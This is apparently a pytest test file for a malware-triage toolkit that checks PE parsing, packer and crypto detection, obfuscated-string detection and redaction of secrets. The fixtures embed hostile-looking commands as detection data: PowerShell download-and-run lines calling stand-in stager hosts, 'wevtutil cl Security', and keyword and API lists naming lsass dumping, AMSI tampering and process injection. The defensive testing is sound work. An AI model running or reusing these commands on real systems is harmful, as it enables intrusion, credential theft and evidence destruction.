"""Unit tests for reverse_engineering_triage individual tools."""

import sys
import struct
import pytest
from pathlib import Path
from reverse_engineering_triage.tools.pe_header_inspector import (
    execute_pe_header_inspector,
    parse_pe_bytes,
)
from reverse_engineering_triage.tools.pe_import_export_dumper import (
    execute_pe_import_export_dumper,
)
from reverse_engineering_triage.tools.binary_entropy_packer_detector import (
    execute_binary_entropy_packer_detector,
    calculate_shannon_entropy,
)
from reverse_engineering_triage.tools.capstone_opcode_disassembler import (
    execute_capstone_opcode_disassembler,
    pure_python_disasm,
)
from reverse_engineering_triage.tools.crypto_constant_hunter import (
    execute_crypto_constant_hunter,
    scan_bytes_for_crypto,
)
from reverse_engineering_triage.tools.hex_viewer_differ import (
    execute_hex_viewer_differ,
    diff_binary_streams,
    dump_hex_view,
)
from reverse_engineering_triage.tools.file_magic_signature_identifier import (
    execute_file_magic_signature_identifier,
    identify_buffer_signature,
)
from reverse_engineering_triage.tools.string_obfuscation_detector import (
    execute_string_obfuscation_detector,
    extract_plain_strings,
    detect_base64_payloads,
    scan_single_byte_xor,
)
from reverse_engineering_triage.tools.dll_dependency_walker import (
    execute_dll_dependency_walker,
)
from reverse_engineering_triage.tools.shellcode_emulator_runner import (
    execute_shellcode_emulator_runner,
    analyze_shellcode_bytes,
)


def create_synthetic_pe_bytes() -> bytes:
    """Construct a minimal valid PE32+ header structure for testing."""
    # DOS Header: MZ, 0x3C points to offset 64 (0x40)
    dos_hdr = bytearray(64)
    dos_hdr[0:2] = b"MZ"
    struct.pack_into("<I", dos_hdr, 0x3C, 64)

    # PE Signature: PE\0\0
    pe_sig = b"PE\x00\x00"

    # COFF File Header: 20 bytes
    # Machine=0x8664 (AMD64), num_sections=1, time=1700000000, sym_ptr=0, sym_num=0, opt_size=112, chars=0x0022
    coff_hdr = struct.pack("<HHIIIHH", 0x8664, 1, 1700000000, 0, 0, 112, 0x0022)

    # Optional Header: PE32+ (magic=0x20B)
    opt_hdr = bytearray(112)
    struct.pack_into("<H", opt_hdr, 0, 0x020B)
    struct.pack_into("<I", opt_hdr, 16, 0x1000)  # EntryPoint
    struct.pack_into("<Q", opt_hdr, 24, 0x140000000)  # ImageBase
    struct.pack_into("<H", opt_hdr, 68, 3)  # Subsystem = CUI
    struct.pack_into("<H", opt_hdr, 70, 0x0140)  # ASLR | DEP

    # Section Header: 40 bytes
    sec_hdr = bytearray(40)
    sec_hdr[0:5] = b".text"
    struct.pack_into("<IIII", sec_hdr, 8, 0x1000, 0x1000, 0x200, 0x200)

    # Padding and Section Data
    body = bytearray(0x200 + 0x200)
    prefix = bytes(dos_hdr) + pe_sig + coff_hdr + bytes(opt_hdr) + bytes(sec_hdr)
    body[0:len(prefix)] = prefix
    # Add some sample text code
    body[0x200:0x204] = b"\x90\x90\x90\xc3"
    return bytes(body)


def test_pe_header_inspector_synthetic():
    """Verify parsing of synthetic PE header."""
    pe_data = create_synthetic_pe_bytes()
    res = execute_pe_header_inspector(data_bytes=pe_data)
    assert res["is_pe"] is True
    assert "AMD64" in res["architecture"]
    assert res["optional_header_magic"] == "PE32+ (64-bit)"
    assert res["subsystem"] == "Windows CUI (Console)"
    assert res["aslr_support"] is True
    assert res["dep_support"] is True


def test_pe_import_export_dumper_system():
    """Verify import dumper runs on python.exe or returns clean empty record."""
    res = execute_pe_import_export_dumper(file_path=sys.executable)
    assert "dll_count" in res
    assert "total_imports" in res
    assert "has_suspicious_apis" in res


def test_shannon_entropy_calculation():
    """Verify mathematical entropy calculation."""
    # Uniform single byte: entropy = 0.0
    zero_entropy = calculate_shannon_entropy(b"\x00" * 100)
    assert zero_entropy == 0.0

    # Max entropy (all 256 byte values equally distributed)
    all_bytes = bytes(range(256))
    max_entropy = calculate_shannon_entropy(all_bytes)
    assert round(max_entropy, 2) == 8.00


def test_entropy_packer_detector():
    """Verify packer detection on buffer with UPX marker."""
    sample = b"MZ" + b"\x00" * 100 + b"UPX0" + b"\x00" * 50
    res = execute_binary_entropy_packer_detector(data_bytes=sample)
    assert "UPX" in res["packer_signatures_detected"]
    assert res["is_likely_packed"] is True


def test_capstone_disassembler():
    """Verify disassembly of x86/x64 instructions."""
    # 55 48 89 e5 31 c0 5d c3 -> push rbp; mov rbp, rsp; xor eax, eax; pop rbp; ret
    raw = bytes.fromhex("554889e531c05dc3")
    res = execute_capstone_opcode_disassembler(code_bytes=raw, arch="x64")
    assert res["total_bytes"] == 8
    assert res["instruction_count"] > 0
    mnemonics = [ins["mnemonic"] for ins in res["instructions"]]
    assert "ret" in mnemonics or "push" in mnemonics


def test_crypto_constant_hunter():
    """Verify detection of embedded AES S-Box and ChaCha20 constant."""
    sample = (
        b"\x00" * 16
        + bytes([0x63, 0x7C, 0x77, 0x7B, 0xF2, 0x6B, 0x6F, 0xC5,
                 0x30, 0x01, 0x67, 0x2B, 0xFE, 0xD7, 0xAB, 0x76])
        + b"\x00" * 8
        + b"expand 32-byte k"
    )
    res = execute_crypto_constant_hunter(data_bytes=sample)
    assert res["crypto_constants_found"] >= 2
    assert "AES / Rijndael" in res["algorithms_detected"]
    assert "ChaCha20 / Salsa20" in res["algorithms_detected"]


def test_hex_viewer_and_diff():
    """Verify hex dump formatting and binary diff comparison."""
    data_a = b"AAAA1234BBBB"
    data_b = b"AAAA9999BBBB"
    res = execute_hex_viewer_differ(data_a=data_a, data_b=data_b)
    assert res["mode"] == "diff"
    assert res["diff"]["identical"] is False
    assert res["diff"]["total_differences"] == 4
    assert res["diff"]["similarity_percentage"] < 100.0


def test_file_magic_signature():
    """Verify file format identification from signatures."""
    pdf_bytes = b"%PDF-1.7\n%some content"
    res_pdf = execute_file_magic_signature_identifier(data_bytes=pdf_bytes)
    assert res_pdf["identified"] is True
    assert "PDF" in res_pdf["format_name"]

    elf_bytes = b"\x7fELF\x02\x01\x01\x00"
    res_elf = execute_file_magic_signature_identifier(data_bytes=elf_bytes)
    assert res_elf["identified"] is True
    assert "ELF" in res_elf["format_name"]


def test_string_obfuscation_detector():
    """Verify extraction of plain strings and detection of XOR-obfuscated keywords."""
    plain = b"This is a sample plain text string inside a binary."
    # XOR obfuscate "cmd.exe" with key 0x55
    xor_kw = bytes([b ^ 0x55 for b in b"cmd.exe"])
    data = plain + b"\x00\x00" + xor_kw + b"\x00\x00"

    res = execute_string_obfuscation_detector(data_bytes=data)
    assert res["plain_strings_count"] > 0
    assert res["xor_obfuscated_count"] >= 1
    found_keywords = [m["keyword"] for m in res["xor_obfuscated_matches"]]
    assert "cmd.exe" in found_keywords


def test_dll_dependency_walker_empty():
    """Verify dependency walker handles empty args cleanly."""
    res = execute_dll_dependency_walker(file_path=None)
    assert res["total_dependencies"] == 0
    assert "note" in res


def test_shellcode_analyzer():
    """Verify static shellcode analysis detects Call-Pop Get-PC and null bytes."""
    # e8 00 00 00 00 58 -> call $+5; pop eax
    # followed by NOPs and ret
    sc_data = b"\xe8\x00\x00\x00\x00\x58\x90\x90\x90\x90\xc3"
    res = execute_shellcode_emulator_runner(data_bytes=sc_data)
    assert res["total_bytes"] == len(sc_data)
    assert res["has_null_bytes"] is True
    assert res["get_pc_detected"] is True
    assert res["nop_sled_detected"] is True


def test_pe_header_optional_size_boundary():
    """Verify PE optional header bounds check prevents out-of-range dll_chars reads."""
    raw = bytearray(create_synthetic_pe_bytes())
    # Set size_opt_hdr = 70 in COFF header (at e_lfanew + 4 + 16 = 84) -> must skip dll_chars at offset 70..71 safely
    struct.pack_into("<H", raw, 84, 70)
    res = execute_pe_header_inspector(data_bytes=bytes(raw))
    assert res["is_pe"] is True
    assert res["aslr_support"] is False
    assert res["dep_support"] is False

    # Set size_opt_hdr = 72 -> must safely parse subsystem & ASLR/DEP even below 86
    struct.pack_into("<H", raw, 84, 72)
    res_72 = execute_pe_header_inspector(data_bytes=bytes(raw))
    assert res_72["aslr_support"] is True
    assert res_72["dep_support"] is True


def test_string_obfuscation_embedded_base64_and_min_len():
    """Verify embedded Base64 token extraction and min_len >= 1 guard."""
    import base64
    encoded = base64.b64encode(b"powershell -enc hidden_payload").decode("ascii")
    blob = f"cmd={encoded}".encode("ascii")
    res = execute_string_obfuscation_detector(data_bytes=blob)
    assert res["base64_candidates_count"] == 1
    assert "powershell" in res["base64_candidates"][0]["decoded_preview"]

    with pytest.raises(ValueError):
        extract_plain_strings(b"hello", min_len=0)


def test_shellcode_nop_threshold_consistency():
    """Verify 3 NOP bytes do not misreport longest_nop_sled when nop_sled_detected is False."""
    res = analyze_shellcode_bytes(b"\x90\x90\x90\xc3")
    assert res["nop_sled_detected"] is False
    assert res["longest_nop_sled"] == 0


def test_utf16le_base64_hex_ip_redaction_and_modern_packers():
    """Verify UTF-16LE Base64, hex payloads, public IP redaction, and modern packer signatures."""
    import base64
    ps_cmd = "IEX http://198.51.100.77/payload.ps1 local 192.168.1.5"
    b64_utf16 = base64.b64encode(ps_cmd.encode("utf-16-le")).decode("ascii")
    hex_cmd = b"powershell -w hidden".hex()
    blob = (
        f"enc={b64_utf16} hex={hex_cmd} "
        f"cred=https://admin:SecretPass!@203.0.113.55/drop"
    ).encode("ascii")

    obf = execute_string_obfuscation_detector(data_bytes=blob)
    assert obf["is_obfuscated"] is True
    assert obf["base64_candidates_count"] == 1
    b64_entry = obf["base64_candidates"][0]
    assert b64_entry["encoding"] == "utf-16-le"
    assert "[REDACTED-IP]" in b64_entry["decoded_preview"]
    assert "198.51.100.77" not in b64_entry["decoded_preview"]
    assert "192.168.1.5" in b64_entry["decoded_preview"]

    assert obf["hex_candidates_count"] == 1
    assert "powershell" in obf["hex_candidates"][0]["decoded_preview"]

    joined_plain = "\n".join(obf["sample_plain_strings"])
    assert "SecretPass!" not in joined_plain
    assert "203.0.113.55" not in joined_plain
    assert "[REDACTED-IP]" in joined_plain

    pe_pyi = create_synthetic_pe_bytes() + b"\x00MEI\x0c\x0b\x0a\x0b\x0e__pyarmor__"
    pk = execute_binary_entropy_packer_detector(data_bytes=pe_pyi)
    assert pk["is_likely_packed"] is True
    assert "PyInstaller" in pk["packer_signatures_detected"]
    assert "PyArmor" in pk["packer_signatures_detected"]


def test_privacy_ipv6_tokens_pdb_user_paths_and_idempotency():
    from reverse_engineering_triage.tools._privacy import (
        is_local_ip,
        is_public_ip,
        sanitize_binary_text,
    )

    assert is_local_ip("::1") is True
    assert is_local_ip("::ffff:127.0.0.1") is True
    assert is_public_ip("2001:db8::9") is True
    assert is_public_ip("::ffff:203.0.113.5") is True
    assert is_public_ip("10:12:45") is False

    raw = (
        "10:12:45 c2=https://u:pw@203.0.113.9/stager "
        "v6=2001:4860:4860::8888 mapped=::ffff:198.51.100.3 local=127.0.0.1/::1 "
        r"tok=github_pat_1234567890abcdef pdb=C:\Users\nuns\src\agent.pdb C:\Users\Public\ok"
    )
    once = sanitize_binary_text(raw)
    assert once == sanitize_binary_text(once)
    assert "10:12:45" in once
    assert "203.0.113.9" not in once
    assert "pw" not in once
    assert "2001:4860:4860::8888" not in once
    assert "198.51.100.3" not in once
    assert "github_pat_1234567890abcdef" not in once
    assert "C:\\Users\\[REDACTED-USER]" in once
    assert "C:\\Users\\Public\\ok" in once
    assert "127.0.0.1" in once


def test_pe_header_cfg_high_entropy_aslr_and_sanitized_pdb_paths():
    raw = bytearray(create_synthetic_pe_bytes())
    # opt_offset is at e_lfanew(64) + 24 = 88; dll_chars at opt_offset + 70 = 158
    # Enable HIGH_ENTROPY_VA (0x0020) | DYNAMIC_BASE (0x0040) | NX_COMPAT (0x0100) | GUARD_CF (0x4000)
    struct.pack_into("<H", raw, 158, 0x4160)
    blob = bytes(raw) + rb"\x00RSDS\x00C:\Users\abdelrahman\build\tool.pdb\x00"
    res = execute_pe_header_inspector(data_bytes=blob)
    assert res["aslr_support"] is True
    assert res["high_entropy_va"] is True
    assert res["dep_support"] is True
    assert res["cfg_support"] is True
    assert len(res["sha256"]) == 64
    assert any("[REDACTED-USER]" in p and "abdelrahman" not in p for p in res["pdb_debug_paths"])


def test_pefile_close_resource_safety_and_nsis_packer_detection():
    nsis_pe = create_synthetic_pe_bytes() + b"\x00NullsoftInst"
    pk = execute_binary_entropy_packer_detector(data_bytes=nsis_pe)
    assert pk["is_likely_packed"] is True
    assert "NSIS" in pk["packer_signatures_detected"]

    dumped = execute_pe_import_export_dumper(data_bytes=b"MZ" + b"\x00" * 100)
    assert "imports" in dumped


def test_pe_overlay_authenticode_and_forward_slash_pdb():
    """Verify PE overlay entropy detection, Authenticode directory check, and forward-slash PDB redaction."""
    import hashlib

    raw = bytearray(create_synthetic_pe_bytes())
    # Set PE32+ NumberOfRvaAndSizes (opt_offset=88 + 108 = 196) = 16, Security Directory (#4) at 88 + 112 + 32 = 232
    # Grow size_opt_hdr from 112 to 240 inside COFF header (at offset 84) and place section header right after
    dos_and_coff = bytearray(raw[:88])
    struct.pack_into("<H", dos_and_coff, 84, 240)
    opt_hdr = bytearray(240)
    struct.pack_into("<H", opt_hdr, 0, 0x020B)
    struct.pack_into("<I", opt_hdr, 16, 0x1000)
    struct.pack_into("<Q", opt_hdr, 24, 0x140000000)
    struct.pack_into("<H", opt_hdr, 68, 3)
    struct.pack_into("<H", opt_hdr, 70, 0x0140)
    struct.pack_into("<I", opt_hdr, 108, 16)
    struct.pack_into("<II", opt_hdr, 112 + 32, 0x2000, 0x120)
    sec_hdr = bytearray(40)
    sec_hdr[0:5] = b".text"
    struct.pack_into("<IIII", sec_hdr, 8, 0x1000, 0x1000, 0x200, 0x400)

    pe_body = bytearray(0x600)
    header = bytes(dos_and_coff) + bytes(opt_hdr) + bytes(sec_hdr)
    pe_body[:len(header)] = header

    high_entropy_overlay = b"".join(hashlib.sha256(f"blk-{i}".encode()).digest() for i in range(20))
    pdb_trailer = b"\x00C:/Users/abdelrahman/src/mingw_agent.pdb\x00"
    payload = bytes(pe_body) + high_entropy_overlay + pdb_trailer

    pe_info = execute_pe_header_inspector(data_bytes=payload)
    assert pe_info["has_authenticode_dir"] is True
    assert pe_info["overlay_bytes"] == len(high_entropy_overlay) + len(pdb_trailer)
    assert any("[REDACTED-USER]" in p and "abdelrahman" not in p for p in pe_info["pdb_debug_paths"])

    pk_info = execute_binary_entropy_packer_detector(data_bytes=payload)
    assert pk_info["has_overlay"] is True
    assert pk_info["overlay_high_entropy"] is True
    assert pk_info["overlay_entropy"] >= 7.0
    assert pk_info["is_likely_packed"] is True


def test_crypto_hunter_tea_sha1_sha512_and_salsa128():
    """Verify detection of TEA/XTEA delta, Salsa20 128-bit sigma, SHA-1, and SHA-512 constants."""
    sample = (
        struct.pack("<I", 0x9E3779B9)
        + b"\x00\x00expand 16-byte k\x00\x00"
        + struct.pack("<IIIII", 0x67452301, 0xEFCDAB89, 0x98BADCFE, 0x10325476, 0xC3D2E1F0)
        + struct.pack(">Q", 0x6A09E667F3BCC908)
    )
    res = execute_crypto_constant_hunter(data_bytes=sample)
    algos = set(res["algorithms_detected"])
    assert {"TEA / XTEA", "ChaCha20 / Salsa20", "SHA-1", "SHA-512"}.issubset(algos)


def test_base64_zlib_urlsafe_and_proxy_auth_privacy():
    """Verify decoding of layered zlib+base64 and URL-safe base64 payloads with full redaction."""
    import base64
    import zlib
    from reverse_engineering_triage.tools._privacy import sanitize_binary_text

    stage_txt = (
        r"powershell -nop http://203.0.113.42/stager "
        "Proxy-Authorization: Basic secret998877 C:/Users/abdelrahman/run.ps1"
    )
    compressed = zlib.compress(stage_txt.encode("utf-8"))
    url_safe_b64 = base64.urlsafe_b64encode(compressed).decode("ascii")
    std_b64 = base64.b64encode(compressed).decode("ascii")

    res_url = execute_string_obfuscation_detector(
        data_bytes=f"blob={url_safe_b64}".encode("ascii")
    )
    assert res_url["is_obfuscated"] is True
    assert res_url["base64_candidates_count"] >= 1
    entry = res_url["base64_candidates"][0]
    assert entry["encoding"] == "zlib+ascii"
    assert "203.0.113.42" not in entry["decoded_preview"]
    assert "[REDACTED-IP]" in entry["decoded_preview"]
    assert "secret998877" not in entry["decoded_preview"]

    res_std = execute_string_obfuscation_detector(
        data_bytes=f"stager_{std_b64}".encode("ascii")
    )
    assert res_std["base64_candidates_count"] >= 1
    assert res_std["base64_candidates"][0]["encoding"] == "zlib+ascii"

    redacted = sanitize_binary_text(stage_txt + " C:/Users/Public/keep.txt")
    assert redacted == sanitize_binary_text(redacted)
    assert "abdelrahman" not in redacted
    assert "C:/Users/[REDACTED-USER]" in redacted
    assert "C:/Users/Public/keep.txt" in redacted


def test_privacy_prose_guard_xor_lsass_amsi_and_pe_mitigation_advisories():
    from reverse_engineering_triage.tools._privacy import sanitize_binary_text

    sample = (
        'Authorization: rawtok444 X-Goog-Api-Key: goog_9988 '
        'password="qSec!" "client_secret": "sec_12345" '
        'ghs_serviceToken1234 '
        'Basic docs explain Token bucket and Password failed prose'
    )
    once = sanitize_binary_text(sample)
    assert once == sanitize_binary_text(once)
    assert "Authorization: [REDACTED-SECRET]" in once
    assert "rawtok444" not in once
    assert "goog_9988" not in once
    assert 'password="[REDACTED-SECRET]"' in once
    assert "qSec!" not in once
    assert '"client_secret": "[REDACTED-SECRET]"' in once
    assert "sec_12345" not in once
    assert "ghs_serviceToken1234" not in once
    assert "Basic docs explain Token bucket and Password failed prose" in once

    xor_key = 0x5A
    xored = bytes(b ^ xor_key for b in b"AmsiScanBuffer procdump lsass.exe")
    obf = execute_string_obfuscation_detector(data_bytes=xored)
    found_keywords = {h["keyword"] for h in obf["xor_obfuscated_matches"]}
    assert {"AmsiScanBuffer", "procdump", "lsass.exe"}.issubset(found_keywords)

    pe_res = execute_pe_header_inspector(data_bytes=create_synthetic_pe_bytes())
    assert "force_integrity" in pe_res
    assert "CFG (GUARD_CF)" in pe_res["missing_mitigations"]
    assert "Authenticode Signature" in pe_res["missing_mitigations"]


def test_privacy_linux_home_unspecified_ip_short_keys_credential_taxonomy_and_lolbas_keywords(monkeypatch):
    import sys
    import types
    from reverse_engineering_triage.tools._privacy import is_local_ip, is_public_ip, sanitize_binary_text
    from reverse_engineering_triage.tools.pe_import_export_dumper import (
        SUSPICIOUS_API_TAXONOMY,
        execute_pe_import_export_dumper,
    )

    assert is_local_ip("0.0.0.0") is True
    assert is_local_ip("::") is True
    assert is_public_ip("0.0.0.0") is False
    assert is_public_ip("::") is False

    raw_text = (
        "bind=http://0.0.0.0:8080/health egress=http://198.51.100.42:9000/c2 "
        "path=/home/abdelrahman/.ssh/id_rsa refresh_token=rt_secret999 "
        'secret_key="skey_12345" key1=sk-proj-abc123456789 key2=AIza1234567890abcdef'
    )
    cleaned = sanitize_binary_text(raw_text)
    assert cleaned == sanitize_binary_text(cleaned)
    assert "http://0.0.0.0:8080/health" in cleaned
    assert "198.51.100.42" not in cleaned
    assert "[REDACTED-IP]:9000/c2" in cleaned
    assert "abdelrahman" not in cleaned
    assert "/home/[REDACTED-USER]/.ssh/id_rsa" in cleaned
    assert "rt_secret999" not in cleaned
    assert "skey_12345" not in cleaned
    assert "sk-proj-abc123456789" not in cleaned
    assert "AIza1234567890abcdef" not in cleaned

    assert {"MiniDumpWriteDump", "CredEnumerateW"}.issubset(SUSPICIOUS_API_TAXONOMY["Credential Access"])
    assert {"AmsiScanBuffer", "EtwEventWrite"}.issubset(SUSPICIOUS_API_TAXONOMY["Defense & Telemetry Tampering"])
    assert {"VirtualAlloc", "NtProtectVirtualMemory"}.issubset(SUSPICIOUS_API_TAXONOMY["Process Injection"])

    class FakeImport:
        def __init__(self, name: bytes):
            self.name = name
            self.ordinal = 1

    class FakeEntry:
        def __init__(self, dll: bytes, funcs: list[bytes]):
            self.dll = dll
            self.imports = [FakeImport(fn) for fn in funcs]

    class FakePE:
        def __init__(self, data=None, fast_load=False):
            self.DIRECTORY_ENTRY_IMPORT = [
                FakeEntry(b"dbghelp.dll", [b"MiniDumpWriteDump", b"SymInitialize"]),
                FakeEntry(b"ntdll.dll", [b"NtProtectVirtualMemory", b"EtwEventWrite"]),
                FakeEntry(b"kernel32.dll", [b"GetSystemInfo"]),
            ]

        def close(self):
            return None

    fake_mod = types.SimpleNamespace(PE=FakePE)
    monkeypatch.setitem(sys.modules, "pefile", fake_mod)
    filtered = execute_pe_import_export_dumper(data_bytes=b"MZ", filter_suspicious=True)
    assert filtered["has_suspicious_apis"] is True
    assert "dbghelp.dll!MiniDumpWriteDump" in filtered["suspicious_apis"]["Credential Access"]
    assert "ntdll.dll!NtProtectVirtualMemory" in filtered["suspicious_apis"]["Process Injection"]
    assert "ntdll.dll!EtwEventWrite" in filtered["suspicious_apis"]["Defense & Telemetry Tampering"]
    assert "kernel32.dll" not in filtered["imports"]
    assert filtered["imports"]["dbghelp.dll"] == ["MiniDumpWriteDump"]

    xor_payload = bytes(b ^ 0x33 for b in b"wevtutil cl Security ntdsutil vssadmin CommandLineEventConsumer")
    obf = execute_string_obfuscation_detector(data_bytes=xor_payload)
    hits = {h["keyword"] for h in obf["xor_obfuscated_matches"]}
    assert {"wevtutil", "ntdsutil", "vssadmin", "CommandLineEventConsumer"}.issubset(hits)


def test_pe_timestamp_anomalies_b64_boundary_secret_scrub_and_taxonomy_updates():
    import base64
    from reverse_engineering_triage.tools._privacy import sanitize_binary_text
    from reverse_engineering_triage.tools.pe_import_export_dumper import SUSPICIOUS_API_TAXONOMY

    # 1. Privacy regex parity: 12-char AQ./SG./hf_, ';' delimiters, and idempotent CLI flags
    sample = (
        "--api-key cliSecret99 AQ.Abcdef123456 SG.Abcdef123456 hf_ab-cd_123456 "
        r"win=C:\Users\Abdelrahman;ok nix=/home/abdelrahman;ok Token bucket ok"
    )
    once = sanitize_binary_text(raw := sample)
    assert once == sanitize_binary_text(once)
    for leaked in ("cliSecret99", "AQ.Abcdef123456", "SG.Abcdef123456", "hf_ab-cd_123456", "Abdelrahman", "abdelrahman"):
        assert leaked not in once
    assert "--api-key [REDACTED-SECRET]" in once
    assert r"C:\Users\[REDACTED-USER];ok" in once
    assert "/home/[REDACTED-USER];ok" in once
    assert "Token bucket ok" in once

    # 2. PE compile timestamp anomaly detection (zero wiped + 0xFFFFFFFF implausible future)
    zero_pe = bytearray(create_synthetic_pe_bytes())
    struct.pack_into("<I", zero_pe, 64 + 8, 0)
    assert execute_pe_header_inspector(data_bytes=bytes(zero_pe))["timestamp_anomaly"] == "zero_epoch_wiped"

    future_pe = bytearray(create_synthetic_pe_bytes())
    struct.pack_into("<I", future_pe, 64 + 8, 0xFFFFFFFF)
    future_res = execute_pe_header_inspector(data_bytes=bytes(future_pe))
    assert future_res["timestamp_anomaly"] == "implausible_future"
    assert "2106" in future_res["compile_time_utc"]

    # 3. Base64 decoded_preview must scrub tokens that straddle char 100 BEFORE slicing
    long_secret_cmd = ("A" * 93) + " AQ.Abcdef1234567890"
    b64_blob = base64.b64encode(long_secret_cmd.encode("ascii"))
    res_b64 = execute_string_obfuscation_detector(data_bytes=b64_blob)
    assert res_b64["base64_candidates_count"] == 1
    assert "AQ.Abcdef1234567890" not in res_b64["base64_candidates"][0]["decoded_preview"]
    assert "[REDACTED-SECRET]" in res_b64["base64_candidates"][0]["decoded_preview"]

    # 4. New XOR loader keywords & expanded PE API taxonomy & scrubbed missing file path
    xor_loader = bytes(b ^ 0x22 for b in b"FromBase64String DownloadString")
    loader_res = execute_string_obfuscation_detector(data_bytes=xor_loader)
    assert {"FromBase64String", "DownloadString"}.issubset(
        {h["keyword"] for h in loader_res["xor_obfuscated_matches"]}
    )
    assert "SetUnhandledExceptionFilter" in SUSPICIOUS_API_TAXONOMY["Anti-Analysis & Debugging"]
    assert "WinHttpConnect" in SUSPICIOUS_API_TAXONOMY["Egress & Networking"]

    with pytest.raises(FileNotFoundError) as exc_info:
        execute_pe_import_export_dumper(file_path=r"C:\Users\Abdelrahman\nonexistent.exe")
    assert "Abdelrahman" not in str(exc_info.value)
    assert "[REDACTED-USER]" in str(exc_info.value)


